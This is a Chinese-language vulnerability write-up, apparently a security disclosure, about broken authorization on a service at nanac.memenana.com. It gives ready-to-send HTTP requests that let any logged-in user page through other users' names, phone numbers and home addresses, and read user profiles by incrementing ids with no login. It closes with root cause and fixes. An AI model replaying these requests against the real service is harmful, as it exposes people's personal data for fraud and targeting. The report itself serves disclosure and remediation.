# nanac /userAddress/all 水平越权：普通登录用户读取全量他人收货地址

## 结论

后端 list 接口处于全局鉴权过滤器内（无 token → 401），但**只校验登录、不校验角色与数据归属**：
`Authorization` 里的 accessToken（普通用户，admin=false）对应的 userId 被完全忽略，
接口直接按请求体里的分页参数返回 `user_address` 全表。

## 请求 / 响应（脱敏）

### 1) 命中：普通用户 token 拿到他人地址

```
POST /userAddress/all HTTP/1.1
Host: nanac.memenana.com
Authorization: Bearer <REDACTED>
Content-Type: application/json

{"page":1,"size":2,"query":{}}
```

```
HTTP/1.1 200
{
  "content": [
    {"id":"21799302","userId":"17526297","provinceName":"广东省","cityName":"深圳市",
     "districtName":"南山区","address":"大冲商务中心A座3203室","name":"胡*","phone":"132****9313","def":true},
    {"id":"21799303","userId":"18029793","name":"伍*","phone":"130****1378"}
  ],
  "totalElements": "41",
  "totalPages": "21"
}
```

判据三点同时成立：
- 当前会话 userId 与 `content[].userId` 不一致（17526297 / 18029793 ≠ 本人）；
- `totalElements=41` 远大于本人地址条数，且 `totalPages=21` → 可翻页取全表；
- 返回字段为姓名 + 手机号 + 省市区 + 详细住址，属直接可用的 PII。

### 2) 对照：去掉 token 即 401（证明鉴权存在，缺的是授权）

```
POST /userAddress/all HTTP/1.1
Host: nanac.memenana.com
Content-Type: application/json

{"page":1,"size":2,"query":{}}
```

```
HTTP/1.1 401            (845 字节统一 401 页：<img src="../static/401.png">)
```

### 3) 同病接口：/userCoupon/all

```
POST /userCoupon/all HTTP/1.1
Host: nanac.memenana.com
Authorization: Bearer <REDACTED>
Content-Type: application/json

{"page":1,"size":2,"query":{}}
```

```
HTTP 200
{"content":[{"id":"55858204","userId":"38632813","couponId":"1","name":"...","used":false}],"totalElements":"..."}
```

→ 同一 token 返回他人 userId 的优惠券；说明是「全项目 list 接口未按当前用户过滤」的系统性问题，不是单点。

### 4) 附带：/user/get/{id} 完全免鉴权

```
GET /user/get/38609045 HTTP/1.1
Host: nanac.memenana.com
（无 Authorization / Cookie）
```

```
HTTP 200
{"id":"38609045","tenantId":"1","username":"...","email":"***@qq.com","admin":false,"inviterId":"38609020"}
```

不存在的 id：
```
HTTP 500 {"code":1009,"error":"No records found."}
```
→ 可按递增 uid 批量读取任意用户资料（含邮箱），属于另一条独立的未鉴权 IDOR。

## 根因

- 全局鉴权过滤器只做 `token 有效 → 放行`，未把 token 解析出的 userId 注入查询条件；
- Controller/Service 的 PageQuery 直接透传给 JPA/Mapper 的 `findAll(query)` 之类的全表分页查询；
- 缺少 `@PreAuthorize("hasRole('ADMIN')")` 之类的角色注解，也缺少 `where userId = currentUser` 的数据归属过滤。

## 影响

普通注册用户即可分页导出全站用户的真实姓名、手机号、详细收货地址（用于社工、精准诈骗、撞库短信面）
以及优惠券资产视图。无需管理员，无需任何越权链，单 token 即可。

## 修复建议

1. list 接口在 Service 层强制注入 `currentUserId`，忽略请求体里任何用户维度字段；
2. 需要全量视图的接口单独建管理端路由并加角色注解；
3. `/user/get/{id}` 加鉴权，并做「本人 or 管理员」归属判断（IDOR）；
4. 统一 401/403 语义：当前存在时 401、无权时应为 403，本次全部落成 401 页说明没有区分。
